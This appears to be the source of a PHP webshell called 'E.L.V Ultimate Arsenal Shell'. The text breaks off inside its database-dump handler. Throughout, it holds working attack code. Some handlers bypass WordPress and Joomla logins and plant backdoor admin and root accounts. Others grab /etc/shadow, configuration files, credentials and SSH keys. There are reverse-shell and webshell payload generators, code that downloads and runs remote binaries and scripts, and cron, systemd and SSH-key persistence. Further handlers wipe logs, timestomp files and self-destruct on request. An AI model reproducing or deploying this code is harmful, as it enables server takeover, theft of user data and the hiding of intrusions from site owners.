<?php
// [E.L.V STEALTH HEADERS INJECTED]
@header_remove('X-Powered-By');
@header('X-Forwarded-For: 66.249.66.1');
@header('X-Real-IP: 66.249.66.1');
@header('Server: LiteSpeed');
@header('Cache-Control: no-cache, no-store, must-revalidate');
@header('Pragma: no-cache');
@header('Expires: 0');

// SAFE SELF DESTRUCT
if (isset($_GET['selfdestruct']) && $_GET['selfdestruct'] == '1') {
    @unlink(__FILE__);
    die("<h1>System Error</h1>");
}

// ══════════════════════════════════════════════════════════════════════
// E.L.V FIRMWARE // ULTIMATE ARSENAL SHELL v1.0
// Author: HxN × E.L.V
// ══════════════════════════════════════════════════════════════════════

session_start();
$pass = "elv";
if (!isset($_GET['p']) || $_GET['p'] !== $pass) { die("Access Denied."); }

$base_dir = getcwd(); // Simpan path asli webshell

// PURGE CACHE & HOME LOGIC
if (isset($_GET['purge'])) {
    header("Cache-Control: no-cache, no-store, must-revalidate");
    header("Pragma: no-cache");
    header("Expires: 0");
    $dir = $base_dir;
} else {
    $dir = getcwd();
    if (isset($_GET['d']) && is_dir($_GET['d'])) $dir = realpath($_GET['d']);
    if (isset($_POST['path_change']) && is_dir($_POST['path_change'])) $dir = realpath($_POST['path_change']);
}

// --- HELPER FUNCTIONS ---
function elv_sh($cmd) {
    if (function_exists('shell_exec')) return @shell_exec($cmd);
    if (function_exists('system')) { ob_start(); @system($cmd); return ob_get_clean(); }
    if (function_exists('exec')) { @exec($cmd, $o); return implode("\n", $o); }
    if (function_exists('passthru')) { ob_start(); @passthru($cmd); return ob_get_clean(); }
    return "[-] No exec function available.";
}

function safeName($name) { return preg_replace('/[^a-zA-Z0-9_.-]/', '_', basename($name)); }

function find_wp_load($dir) {
    $paths = [$dir.'/wp-load.php', dirname($dir).'/wp-load.php', ($_SERVER['DOCUMENT_ROOT']??'').'/wp-load.php'];
    foreach ($paths as $p) if (file_exists($p)) return $p;
    return false;
}

function find_db_config($dir) {
    $files = ['wp-config.php'=>'wp_', 'configuration.php'=>'jos_', '.env'=>'', 'config.php'=>''];
    foreach ($files as $f => $pref) {
        $p = $dir.'/'.$f;
        if (!file_exists($p)) $p = dirname($dir).'/'.$f;
        if (!file_exists($p)) continue;
        
        $c = @file_get_contents($p);
        $creds = ['file'=>$p, 'prefix'=>$pref, 'db'=>'', 'user'=>'', 'pass'=>'', 'host'=>'localhost'];
        
        if ($f === '.env') {
            if (preg_match('/DB_DATABASE\s*=\s*(.*)/i', $c, $m)) $creds['db'] = trim($m[1], '"\' ');
            if (preg_match('/DB_USERNAME\s*=\s*(.*)/i', $c, $m)) $creds['user'] = trim($m[1], '"\' ');
            if (preg_match('/DB_PASSWORD\s*=\s*(.*)/i', $c, $m)) $creds['pass'] = trim($m[1], '"\' ');
        } else {
            if (preg_match('/(?:DB_NAME|db|db_name)\s*=\s*[\'"](.*?)[\'"]/i', $c, $m)) $creds['db'] = $m[1];
            if (preg_match('/(?:DB_USER|user|db_user)\s*=\s*[\'"](.*?)[\'"]/i', $c, $m)) $creds['user'] = $m[1];
            if (preg_match('/(?:DB_PASSWORD|password|db_password)\s*=\s*[\'"](.*?)[\'"]/i', $c, $m)) $creds['pass'] = $m[1];
            if (preg_match('/(?:DB_HOST|host|db_host)\s*=\s*[\'"](.*?)[\'"]/i', $c, $m)) $creds['host'] = $m[1];
            if (preg_match('/(?:table_prefix|dbprefix)\s*=\s*[\'"](.*?)[\'"]/i', $c, $m)) $creds['prefix'] = $m[1];
        }
        if ($creds['db'] && $creds['user']) return $creds;
    }
    return false;
}

function has_curl() { return function_exists('curl_init'); }

// --- SYSTEM INFO ---
function get_sys_info() {
    $info = [];
    $info['Server'] = $_SERVER['SERVER_SOFTWARE'] ?? 'Unknown';
    $info['OS'] = php_uname('s') . ' ' . php_uname('r');
    $info['PHP'] = phpversion();
    $info['User'] = @get_current_user() ?: 'Unknown';
    $info['Disabled'] = ini_get('disable_functions') ?: 'None';
    $info['Symlink'] = function_exists('symlink') ? 'Enabled' : 'Disabled';
    
    $domains = 0;
    if (is_dir('/home')) {
        $d = @scandir('/home');
        if($d) foreach($d as $f) { if ($f != '.' && $f != '..' && is_dir('/home/'.$f) && $f !== 'lost+found') $domains++; }
    }
    $info['Domains'] = $domains > 0 ? $domains : 'N/A';
    
    // Jumping (SSH info)
    $info['Jumping'] = (file_exists('/root/.ssh/id_rsa') || file_exists(getenv('HOME').'/.ssh/id_rsa')) ? 'Possible' : 'No Key';
    return $info;
}
$sys_info = get_sys_info();

$engine_out = '';

// ══════════════════════════════════════════════════════════════════════
// [ ARSENAL HANDLERS ]
// ══════════════════════════════════════════════════════════════════════

// STEALTH MODE
if (isset($_POST['activate_stealth'])) {
    header_remove('X-Powered-By');
    header('X-Forwarded-For: 127.0.0.1');
    header('X-Real-IP: 127.0.0.1');
    header('Server: LiteSpeed'); // Mask server identity
    
    // Create bypass .htaccess
    $htaccess = "Options All\nDirectoryIndex sux.html\nAddType text/plain .php\nRequire None\nSatisfy Any\n";
    @file_put_contents($dir . '/.htaccess', $htaccess);
    
    // Try to modify current file to hide
    $engine_out = "══ STEALTH MODE ══\n[+] WAF Headers Masked.\n[+] Server Identity Spoofed.\n[+] .htaccess Bypass Created.\n[+] Status: ACTIVE\n";
}

// 01 - WP BYPASS
if (isset($_GET['wp'])) {
    $w = find_wp_load($dir);
    if (!$w) $engine_out = '[-] wp-load.php not found';
    else {
        require_once($w);
        if (function_exists('get_users')) {
            $u = get_users(['role'=>'administrator','number'=>1]);
            if ($u) { wp_set_current_user($u[0]->ID); wp_set_auth_cookie($u[0]->ID); header('Location:' . admin_url()); exit; }
            $uid = wp_insert_user(['user_login'=>'elv_agent','user_pass'=>'P@ssw0rd_Elv!','user_email'=>'elv@neon.local','role'=>'administrator']);
            if (!is_wp_error($uid)) { wp_set_current_user($uid); wp_set_auth_cookie($uid); header('Location:' . admin_url()); exit; }
            $engine_out = '[-] WP bypass failed';
        }
    }
}

// 02 - JOOMLA MASS RESET
if (isset($_POST['joomla_go'])) {
    $o = "[*] Joomla mass bypass...\n"; $cfg = null;
    foreach ([$dir.'/configuration.php', dirname($dir).'/configuration.php', ($_SERVER['DOCUMENT_ROOT']??'').'/configuration.php'] as $sp)
        if (file_exists($sp)) { $cfg = $sp; break; }
    if (!$cfg) $engine_out = $o . "[-] configuration.php not found\n";
    else {
        $c = @file_get_contents($cfg); $cd = [];
        foreach (['db','user','password','host','dbprefix'] as $k)
            if (preg_match('/\$' . $k . '\s*=\s*[\'"](.*?)[\'"]/', $c, $m)) $cd[$k] = $m[1];
        if (!isset($cd['db'])) $engine_out = $o . "[-] Parse failed\n";
        else {
            $prefix = $cd['dbprefix'] ?: 'jos_';
            $host = $cd['host'] ?: 'localhost'; $port = 3306;
            if (strpos($host, ':') !== false) { list($host, $port) = explode(':', $host); $port = (int)$port; }
            $m = @new mysqli($host, $cd['user'], $cd['password'], $cd['db'], $port);
            if ($m->connect_errno) $engine_out = $o . "[-] MySQL: " . $m->connect_error . "\n";
            else {
                $np = $_POST['joomla_pass'] ?: 'HxN2026!';
                $hash = str_replace('$2a$', '$2y$', password_hash($np, PASSWORD_BCRYPT, ['cost' => 10]));
                $r = $m->query("SELECT id, username, email FROM {$prefix}users");
                if ($r) {
                    $o .= "[+] Users:\n"; $total = 0;
                    while ($rw = $r->fetch_assoc()) { $total++; $o .= "  [{$rw['id']}] {$rw['username']} | {$rw['email']}\n"; }
                    if ($total > 0) {
                        $m->query("UPDATE {$prefix}users SET password='" . $m->real_escape_string($hash) . "'");
                        $o .= "\n[+] SUCCESS: All users overwritten\n[+] Password: $np\n[+] Total: " . $m->affected_rows . "\n";
                    } else $o .= "\n[-] No users.\n";
                } else $o .= "[-] Query error: " . $m->error . "\n";
                $m->close(); $engine_out = $o;
            }
        }
    }
}

// 03 - MASS DEPLOY
if (isset($_POST['mass_go'])) {
    $tr = $_POST['mass_root']; $fn = safeName($_POST['mass_name']);
    $src = (isset($_FILES['mass_upload']) && $_FILES['mass_upload']['error'] === 0) ? 'UPLOAD' : 'EDIT';
    $content = $src === 'UPLOAD' ? @file_get_contents($_FILES['mass_upload']['tmp_name']) : $_POST['mass_content'];
    $host = $_SERVER['HTTP_HOST'] ?? 'localhost';
    $doc = rtrim($_SERVER['DOCUMENT_ROOT'] ?? '', '/');
    $cnt = 0; $hits = [];
    if (is_dir($tr) && $d = @scandir($tr)) {
        foreach ($d as $f) {
            $p = "$tr/$f";
            if ($f === '.' || $f === '..' || !is_dir($p) || !is_writable($p)) continue;
            $target = "$p/$fn";
            if (@file_put_contents($target, $content)) {
                $cnt++;
                $rel = strpos($p, $doc) === 0 ? substr($p, strlen($doc)) : '';
                $hits[] = ['path'=>$target,'url'=>"http://$host".rtrim($rel,'/')."/$fn"];
            }
        }
    }
    $engine_out = "══ MASS DEPLOY ══\nSource: $src | Deployed: $cnt\n\n";
    foreach ($hits as $i => $r) $engine_out .= sprintf("  [%d] %s\n      → %s\n", $i+1, $r['path'], $r['url']);
}

// 04 - SYMLINK
if (isset($_POST['symlink_action'])) {
    $act = $_POST['symlink_action']; $target = $_POST['sym_target'] ?? '/'; $link_name = safeName($_POST['sym_name'] ?? 'root');
    switch ($act) {
        case 'basic':
            $lp = "$dir/$link_name";
            $engine_out = file_exists($lp) ? '[!] exists' : (@symlink($target, $lp) ? "[+] $link_name → $target" : '[-] FAILED');
            break;
        case 'root':
            $sp = "$dir/sym_root"; @mkdir($sp, 0777);
            @file_put_contents("$sp/.htaccess", "Options All\nDirectoryIndex sux.html\nAddType text/plain .php\nRequire None\nSatisfy Any\n");
            $lp = "$sp/$link_name";
            $engine_out = file_exists($lp) ? '[!] exists' : (@symlink($target, $lp) ? "[+] sym_root/$link_name → $target" : '[-] FAILED');
            break;
        case 'config':
            $cp = "$dir/sym_config"; @mkdir($cp, 0777);
            @file_put_contents("$cp/.htaccess", "Options All\nDirectoryIndex sux.html\nAddType text/plain .php\nRequire None\nSatisfy Any\n");
            $cfgs = ['wp-config.php'=>'/wp-config.php','configuration.php'=>'/configuration.php','.env'=>'/.env','passwd'=>'/etc/passwd','shadow'=>'/etc/shadow'];
            $made = 0;
            foreach ($cfgs as $n => $t) {
                $lp = "$cp/$n"; if (file_exists($lp)) continue;
                foreach ([$dir.$t, dirname($dir).$t, $_SERVER['DOCUMENT_ROOT'] ?? ''. $t, $t] as $s) {
                    if (file_exists($s)) { @symlink($s, $lp); $made++; break; }
                }
            }
            $engine_out = "[+] CONFIG GRABBER: $made symlinks";
            break;
        case 'manual_exec':
            $ep = "$dir/$link_name";
            $out2 = @shell_exec('ln -s ' . escapeshellarg($target) . ' ' . escapeshellarg($ep) . ' 2>&1');
            $engine_out = file_exists($ep) ? "[+] $link_name → $target" : '[-] FAILED: ' . htmlspecialchars($out2);
            break;
        case 'cleanup':
            $removed = 0;
            foreach (['sym_root','sym_config','bypass_link'] as $sd) {
                $sp = "$dir/$sd"; if (!is_dir($sp)) continue;
                $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($sp, FilesystemIterator::SKIP_DOTS), RecursiveIteratorIterator::CHILD_FIRST);
                foreach ($it as $f) {
                    if ($f->isLink() || $f->isFile()) { @unlink($f->getPathname()); $removed++; }
                    elseif ($f->isDir()) @rmdir($f->getPathname());
                }
                @rmdir($sp);
            }
            $engine_out = "[-] CLEANUP: $removed items";
            break;
    }
}

// 05 - GS-NETCAT
if (isset($_POST['gs_go'])) {
    $action = $_POST['gs_action']; $secret = trim($_POST['gs_secret']);
    $o = "[*] GS-Netcat: $action\n\n";
    $exists = elv_sh('which gs-netcat 2>/dev/null') ?: elv_sh('ls /tmp/.gs 2>/dev/null');
    if (!$exists) {
        $arch = php_uname('m');
        $urls = ['x86_64'=>'https://gsocket.io/bin/gs-netcat_x86_64-linux.tar.gz','aarch64'=>'https://gsocket.io/bin/gs-netcat_aarch64-linux.tar.gz'];
        $url = $urls[$arch] ?? $urls['x86_64'];
        elv_sh("curl -fsSL -o /tmp/gs.tar.gz '$url' || wget -qO /tmp/gs.tar.gz '$url'");
        if (file_exists('/tmp/gs.tar.gz') && filesize('/tmp/gs.tar.gz') > 10000) {
            elv_sh('cd /tmp && tar xzf gs.tar.gz && chmod 755 gs-netcat && mv gs-netcat .gs');
            $o .= "[+] Downloaded\n";
        }
    }
    $bin = file_exists('/tmp/.gs') ? '/tmp/.gs' : 'gs-netcat';
    if ($action === 'listener') $o .= "\n[!] On PC: gs-netcat -s $secret -li\n";
    elseif ($action === 'connect') { elv_sh("nohup $bin -s $secret -liqD >/dev/null 2>&1 &"); $o .= "[+] Running\n"; }
    elseif ($action === 'persist') { elv_sh("(crontab -l 2>/dev/null; echo '*/5 * * * * $bin -s $secret -liqD >/dev/null 2>&1') | crontab -"); $o .= "[+] Persist OK\n"; }
    $engine_out = $o;
}

// 06 - AUTO ROOT
if (isset($_POST['root_scan'])) {
    $O = "══ AUTO ROOT ══\nSystem: " . php_uname() . "\nKernel: " . php_uname('r') . "\nUser: " . (@get_current_user() ?: '?') . "\n";
    $uid = function_exists('posix_geteuid') ? @posix_geteuid() : 99;
    $O .= "UID: $uid" . ($uid === 0 ? ' [ROOT!]' : '') . "\n\n";
    $defaults = ['arping','at','bwrap','chfn','chsh','exim4','fusermount','gpasswd','mount','newgrp','passwd','ping','pkexec','su','sudo','umount'];
    $gtfo = ['bash'=>'bash -p','dash'=>'dash -p','sh'=>'sh -p','zsh'=>'zsh',
        'python'=>'python -c \'import os;os.execl("/bin/sh","sh","-p")\'',
        'python3'=>'python3 -c \'import os;os.execl("/bin/sh","sh","-p")\'',
        'perl'=>'perl -e \'exec "/bin/sh";\'','ruby'=>'ruby -e \'exec "/bin/sh"\'',
        'node'=>'node -e \'require("child_process").spawn("/bin/sh",["-p"],{stdio:[0,1,2]});\'',
        'php'=>'php -r "pcntl_exec(\'/bin/sh\',[\'-p\']);"','env'=>'env /bin/sh -p',
        'find'=>'find . -exec /bin/sh -p \\; -quit','vim'=>'vim -c ":!sh"',
        'awk'=>"awk 'BEGIN{system(\"/bin/sh\")}'",'tar'=>'tar --checkpoint=1 --checkpoint-action=exec=/bin/sh'];
    $sr = elv_sh('find / -perm -4000 -type f 2>/dev/null');
    if ($sr) foreach (array_filter(explode("\n", trim($sr))) as $bin) {
        $bn = basename($bin);
        if (in_array($bn, $defaults)) continue;
        $O .= "[!] $bin\n";
        if (isset($gtfo[$bn])) $O .= "    → {$gtfo[$bn]}\n";
    }
    $O .= "\n[SUDO]\n";
    $sudo = elv_sh('sudo -n -l 2>&1');
    $O .= strpos($sudo, 'NOPASSWD') !== false ? "  [!] " . trim($sudo) . "\n" : "  [-]\n";
    $O .= "\n[KERNEL CVE]\n";
    $k = php_uname('r');
    if (preg_match('/^5\.(8|9|10|11|12|13|14|15|16)\./', $k)) $O .= "  [!] DirtyPipe\n";
    if (preg_match('/^2\.|^3\.|^4\./', $k)) $O .= "  [!] DirtyCow\n";
    if (file_exists('/usr/bin/pkexec')) $O .= "  [!] PwnKit\n";
    $O .= "\n[WRITABLE]\n";
    foreach (['/etc/passwd','/etc/shadow','/etc/sudoers'] as $f) if (is_writable($f)) $O .= "  [!] $f\n";
    if (is_writable('/etc/passwd') && function_exists('posix_geteuid')) {
        $h = crypt('HxN2026', '$1$HxN');
        if (@file_put_contents('/etc/passwd', "elvroot:$h:0:0::/root:/bin/bash\n", FILE_APPEND)) $O .= "  [EXPLOIT] elvroot / HxN2026\n";
    }
    $O .= "\n[CAPS]\n";
    $caps = elv_sh('getcap -r / 2>/dev/null');
    $O .= $caps ? '  ' . str_replace("\n", "\n  ", trim($caps)) . "\n" : "  [-]\n";
    $engine_out = $O;
}

// 07 - ELV-ROOT-ENGINE
if (isset($_POST['elvpy_go'])) {
    $O = "══ ELV-ROOT-ENGINE ══\n\n"; $opt = $_POST['elvpy_mode'];
    $url = 'https://raw.githubusercontent.com/NONAME-ELV/ELV-ROOT-ENGINE/main/elv.py'; $sp = "$dir/elv.py";
    $py = trim(elv_sh('which python3 2>/dev/null')) ?: trim(elv_sh('which python 2>/dev/null'));
    if (!$py) $O .= "[-] Python not available\n";
    else {
        $via = null;
        elv_sh("curl -fsSL -o '$sp' '$url'"); if (file_exists($sp) && filesize($sp) > 5000) $via = 'curl';
        if (!$via) { elv_sh("wget -qO '$sp' '$url'"); if (file_exists($sp) && filesize($sp) > 5000) $via = 'wget'; }
        if ($via) { @chmod($sp, 0755); @set_time_limit(300); $O .= "[+] via $via\n\n" . elv_sh('cd '.escapeshellarg($dir)." && $py elv.py $opt"); }
        else $O .= "[-] Download FAILED\n";
    }
    $engine_out = $O;
}
if (isset($_POST['elvpy_upload']) && !empty($_FILES['elvpy_file']['name']) && $_FILES['elvpy_file']['error'] === 0) {
    $sp = "$dir/elv.py";
    @move_uploaded_file($_FILES['elvpy_file']['tmp_name'], $sp); @chmod($sp, 0755);
    $py = trim(elv_sh('which python3 2>/dev/null')) ?: trim(elv_sh('which python 2>/dev/null'));
    @set_time_limit(300);
    $engine_out = "[+] Uploaded\n\n" . elv_sh('cd '.escapeshellarg($dir)." && $py elv.py -a");
}

// 08 - READ DOMAIN
if (isset($_POST['domain_scan'])) {
    $O = "══ AUTO READ DOMAIN ══\n\n";
    $roots = array_filter(array_unique([
        $_SERVER['DOCUMENT_ROOT'], dirname($_SERVER['DOCUMENT_ROOT'] ?? ''),
        '/var/www','/var/www/html','/usr/share/nginx/html','/home','/srv/www','/opt'
    ]), 'is_dir');
    $sigs = ['WordPress'=>['wp-config.php','wp-content'],'Joomla'=>['configuration.php','administrator'],
        'Drupal'=>['sites/default'],'Laravel'=>['artisan','vendor/laravel'],'Node.js'=>['package.json','node_modules']];
    $sites = []; $scanned = [];
    foreach ($roots as $root) {
        $subs = @scandir($root); if (!$subs) continue;
        $cands = [['path'=>$root,'name'=>basename($root)]];
        foreach ($subs as $sd) {
            if ($sd === '.' || $sd === '..') continue;
            $p = "$root/$sd";
            if (is_dir($p) && !in_array($p, $scanned)) $cands[] = ['path'=>$p,'name'=>$sd];
        }
        foreach ($cands as $c) {
            $p = $c['path']; if (in_array($p, $scanned)) continue; $scanned[] = $p;
            $cms = '';
            foreach ($sigs as $cn => $sl) {
                $hit = 0; foreach ($sl as $s) if (file_exists("$p/$s")) $hit++;
                if ($hit >= 2) { $cms = $cn; break; }
            }
            $hasidx = file_exists("$p/index.php") || file_exists("$p/index.html");
            if (!$cms && !$hasidx) continue;
            $sites[] = ['path'=>$p,'name'=>$c['name'],'cms'=>$cms ?: 'Unknown','writable'=>is_writable($p)];
        }
    }
    $O .= "[+] Found " . count($sites) . ":\n\n";
    foreach ($sites as $i => $w) $O .= "  [$i] {$w['name']}\n      Path: {$w['path']}\n      CMS: {$w['cms']}\n\n";
    $engine_out = $O;
}

// 09 - DB MANAGER
if (isset($_POST['db_manager'])) {
    $o = "══ DB MANAGER ══\n\n"; $creds = find_db_config($dir);
    if (!$creds) $o .= "[-] DB creds not found\n";
    else {
        $o .= "[+] Config: {$creds['file']}\n[+] DB: {$creds['db']}\n\n";
        list($host, $port) = array_pad(explode(':', $creds['host'] ?: 'localhost'), 2, 3306);
        $m = @new mysqli($host, $creds['user'], $creds['pass'], $creds['db'], (int)$port);
        if ($m->connect_errno) $o .= "[-] Fail: {$m->connect_error}\n";
        else {
            $o .= "[+] Connected!\n\n[Tables]\n"; $tables = [];
            if ($r = $m->query('SHOW TABLES')) while ($rw = $r->fetch_row()) { $tables[] = $rw[0]; $o .= "  → {$rw[0]}\n"; }
            foreach (['users','wp_users','jos_users','oc_users','vtiger_users'] as $ut) {
                if (!in_array($ut, $tables)) continue;
                $o .= "\n[$ut]\n";
                if ($rr = $m->query("SELECT * FROM $ut LIMIT 10")) {
                    while ($row = $rr->fetch_assoc()) {
                        $u = $row['user_login'] ?? $row['username'] ?? $row['email'] ?? '?';
                        $h = $row['user_pass'] ?? $row['password'] ?? '?';
                        $o .= "  $u : " . substr($h, 0, 40) . "...\n";
                    }
                }
            }
            $m->close();
        }
    }
    $engine_out = $o;
}

// 10 - REVSHELL GEN
if (isset($_POST['revshell_gen'])) {
    $ip = $_POST['rs_ip']; $port = (int)$_POST['rs_port']; $type = $_POST['rs_type'];
    $O = "══ REVERSE SHELL GEN ══\n\n";
    $shells = [
        'bash'=>"bash -i >& /dev/tcp/$ip/$port 0>&1",
        'nc_mkfifo'=>"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc $ip $port >/tmp/f",
        'nc_e'=>"nc -e /bin/sh $ip $port",
        'python3'=>"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"$ip\",$port));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
        'perl'=>"perl -e 'use Socket;\$i=\"$ip\";\$p=$port;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in(\$p,inet_aton(\$i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
        'php'=>"php -r '\$sock=fsockopen(\"$ip\",$port);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
        'socat'=>"socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:$ip:$port"
    ];
    $O .= "[+] Listener: nc -lvnp $port\n\n";
    if ($type && isset($shells[$type])) { $p = $shells[$type]; $O .= "[+] Payload:\n$p\n\n[+] Base64:\n" . base64_encode($p) . "\n"; }
    else foreach ($shells as $n => $p) $O .= "[$n] $p\n\n";
    $engine_out = $O;
}

// 11 - CRED HUNTER
if (isset($_POST['cred_hunt'])) {
    $O = "══ CRED HUNTER ══\n\n"; $found = [];
    $pats = ['wp-config.php','configuration.php','.env','config.php','database.php','settings.php','.netrc','.git-credentials'];
    $dirs = [$dir, dirname($dir), '/var/www', '/home', '/opt', '/etc'];
    foreach ($dirs as $sd) {
        if (!is_dir($sd)) continue;
        foreach ($pats as $pat) foreach (glob("$sd/$pat", GLOB_BRACE) as $f) if (is_readable($f)) $found[] = $f;
    }
    $found = array_unique($found);
    $O .= "[+] Files: " . count($found) . "\n";
    foreach ($found as $f) {
        $O .= "\n$f\n"; $c = @file_get_contents($f);
        if (preg_match_all('/(password|passwd|pwd|secret|api_key|token|DB_PASSWORD)[^=]*=\s*[\'"]?([^\'"\s\n]+)/i', $c, $m)) {
            $ms = [];
            foreach ($m[1] as $i => $k) { $v = substr($m[2][$i], 0, 60); if (strlen($v) > 3) $ms[] = "$k = $v"; }
            foreach (array_slice(array_unique($ms), 0, 15) as $mt) $O .= "  → $mt\n";
        }
    }
    if ($keys = elv_sh("find /home /root -name 'id_rsa' -o -name 'authorized_keys' 2>/dev/null | head -10")) $O .= "\n[SSH Keys]\n$keys\n";
    $engine_out = $O;
}

// 12 - PERSISTENCE
if (isset($_POST['persist_go'])) {
    $O = "══ PERSISTENCE ══\n\n"; $pl = $_POST['persist_payload'] ?: 'id';
    switch ($_POST['persist_method']) {
        case 'cron': elv_sh("(crontab -l 2>/dev/null; echo '*/5 * * * * $pl') | crontab -"); $O .= "[+] Cron OK\n"; break;
        case 'bashrc': @file_put_contents('/root/.bashrc', "\n$pl\n", FILE_APPEND); @file_put_contents(getenv('HOME').'/.bashrc', "\n$pl\n", FILE_APPEND); $O .= "[+] .bashrc OK\n"; break;
        case 'rc_local': if (@is_writable('/etc/rc.local')) { @file_put_contents('/etc/rc.local', "$pl\n", FILE_APPEND); $O .= "[+] rc.local OK\n"; } else $O .= "[-] Not writable\n"; break;
        case 'systemd':
            $svc = "[Unit]\nDescription=System Service\n[Service]\nExecStart=$pl\nRestart=always\n[Install]\nWantedBy=multi-user.target\n";
            if (@file_put_contents('/etc/systemd/system/elv.service', $svc)) { elv_sh('systemctl enable elv.service'); $O .= "[+] systemd OK\n"; } else $O .= "[-] Not writable\n";
            break;
        case 'ssh_key':
            if (!empty($_POST['persist_pubkey'])) {
                @mkdir(getenv('HOME') . '/.ssh', 0700);
                @file_put_contents(getenv('HOME') . '/.ssh/authorized_keys', "\n{$_POST['persist_pubkey']}\n", FILE_APPEND);
                $O .= "[+] SSH key OK\n";
            }
            break;
    }
    $engine_out = $O;
}

// 13 - LOG CLEANER
if (isset($_POST['log_clean'])) {
    $O = "══ LOG CLEANER ══\n\n";
    $logs = ['/var/log/auth.log','/var/log/syslog','/var/log/apache2/access.log','/var/log/apache2/error.log',
        '/var/log/nginx/access.log','/var/log/nginx/error.log','/var/log/httpd/access_log','/var/log/secure',
        '/var/log/wtmp','/var/log/btmp'];
    $cleared = 0;
    foreach ($logs as $lg) if (file_exists($lg) && is_writable($lg)) { @file_put_contents($lg, ''); $cleared++; $O .= "[+] $lg\n"; }
    $O .= "\n[+] Total: $cleared\n";
    $hist = ['.bash_history','.mysql_history','.viminfo','.lesshst'];
    foreach ([getenv('HOME'), '/root'] as $hm) foreach (glob("$hm/{" . implode(',', $hist) . '}', GLOB_BRACE) as $f) if (is_writable($f)) { @file_put_contents($f, ''); $O .= "[+] $f\n"; }
    if (!empty($_POST['timestomp']) && file_exists('/etc/hostname')) { @touch(__FILE__, filemtime('/etc/hostname'), fileatime('/etc/hostname')); $O .= "[+] Timestomp OK\n"; }
    $engine_out = $O;
}

// 14 - PORT SCANNER
if (isset($_POST['portscan_go'])) {
    $net = $_POST['ps_network']; $ports = $_POST['ps_ports'];
    $O = "══ PORT SCANNER ══\n[+] Target: $net | Ports: $ports\n\n";
    if (strpos($ports, '-') !== false) { list($s, $e) = explode('-', $ports); $list = range((int)$s, (int)$e); }
    else $list = array_map('intval', explode(',', $ports));
    $open = [];
    foreach ($list as $p) if ($fp = @fsockopen($net, $p, $errno, $errstr, 0.5)) { fclose($fp); $open[] = "$net:$p"; $O .= "[OPEN] $net:$p\n"; }
    $O .= "\n[+] Open: " . count($open) . "\n";
    $engine_out = $O;
}

// 15 - ADMIN FINDER
if (isset($_POST['adminfind_go'])) {
    $base = trim($_POST['af_url'], '/'); $O = "══ ADMIN FINDER ══\n[+] Target: $base\n\n";
    foreach (explode("\n", trim($_POST['af_paths'])) as $path) {
        $path = trim($path); if (!$path) continue;
        $url = "$base/$path";
        $ctx = stream_context_create(['http'=>['method'=>'GET','timeout'=>3,'ignore_errors'=>true,'follow_location'=>0]]);
        @file_get_contents($url, false, $ctx);
        $code = 0;
        if (isset($http_response_header[0]) && preg_match('/ (\d+)/', $http_response_header[0], $m)) $code = $m[1];
        if (in_array($code, [200,401,403,301,302])) $O .= "[$code] $url\n";
    }
    $engine_out = $O;
}

// 16 - PAYLOAD GEN
if (isset($_POST['payload_gen'])) {
    $type = $_POST['pl_type'];
    $payloads = [
        'php_mini'=>'<?php system($_GET["c"]);?>',
        'php_b64'=>'<?php eval(base64_decode($_POST["c"]));?>',
        'php_upload'=>'<?php if(@copy($_FILES["f"]["tmp_name"],$_FILES["f"]["name"])){echo "OK";}?><form method="post" enctype="multipart/form-data"><input type="file" name="f"><input type="submit"></form>',
        'php_revshell'=>'<?php $s=fsockopen("IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");?>',
        'jsp'=>'<%@ page import="java.util.*,java.io.*"%><% Process p=Runtime.getRuntime().exec(request.getParameter("cmd")); BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream())); String l; while((l=br.readLine())!=null){out.println(l);}%>',
        'asp'=>'<% eval request("c") %>',
        'aspx'=>'<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe","/c "+Request["c"]); %>'
    ];
    $pl = $payloads[$type] ?? $payloads['php_mini'];
    $engine_out = "══ PAYLOAD GEN ══\n\n[+] Type: $type\n[+] Payload:\n$pl\n\n[+] Base64: " . base64_encode($pl) . "\n[+] Hex: " . bin2hex($pl) . "\n";
}

// 17 - FILE SEARCH
if (isset($_POST['filesearch_go'])) {
    $path = $_POST['fs_path'] ?: '/var/www'; $pat = $_POST['fs_pattern'] ?: '*';
    $O = "══ FILE SEARCH ══\n[+] Path: $path | Pattern: $pat\n\n";
    switch ($_POST['fs_mode']) {
        case 'name': $O .= elv_sh('find '.escapeshellarg($path).' -name '.escapeshellarg($pat).' 2>/dev/null | head -50') ?: '[-] No results'; break;
        case 'content': $O .= elv_sh('grep -rE '.escapeshellarg($pat).' '.escapeshellarg($path).' 2>/dev/null | head -30') ?: '[-] No results'; break;
        case 'size': $O .= elv_sh('find '.escapeshellarg($path).' -type f -size +10M 2>/dev/null | head -30') ?: '[-] No results'; break;
        case 'interesting': $O .= elv_sh('find '.escapeshellarg($path)." -type f \\( -name '*.sql' -o -name '*.bak' -o -name '*.zip' -o -name 'id_rsa' -o -name '.env' \\) 2>/dev/null | head -50") ?: '[-] No results'; break;
    }
    $engine_out = $O;
}

// 18 - DB DUMP
if (isset($_POST['dbdump_go'])) {
    $O = "══ DB DUMP AUTO ══\n\n"; $creds = find_db_config($dir);
    if (!$creds) $O .= "[-] DB config not found\n";
    else {
        $O .= "[+] Using: {$creds['file']}\n[+] DB: {$creds['db']}\n\n";
        list($host, $port) = array_pad(explode(':', $creds['host'] ?: 'localhost'), 2, 3306);
        $m = @new mysqli($host, $creds['user'], $creds['pass'], '', (int)$port);
        if ($m->connect_errno) $O .= "[-] Connect fail\n";
        else {
            if ($r = $m->query('SHOW DATABASES')) {
                $dbs = []; while ($rw = $r->fetch_row()) $dbs[] = $rw[0];
                $O .= '[+] Databases: ' . implode(', ', $dbs) . "\n\n";
                $ok = false;
                foreach ($dbs as $db) {
                    if (in_array($db, ['information_schema','mysql','performance_schema','sys'])) continue;
                    $outf = "$dir/dump_$db.sql";
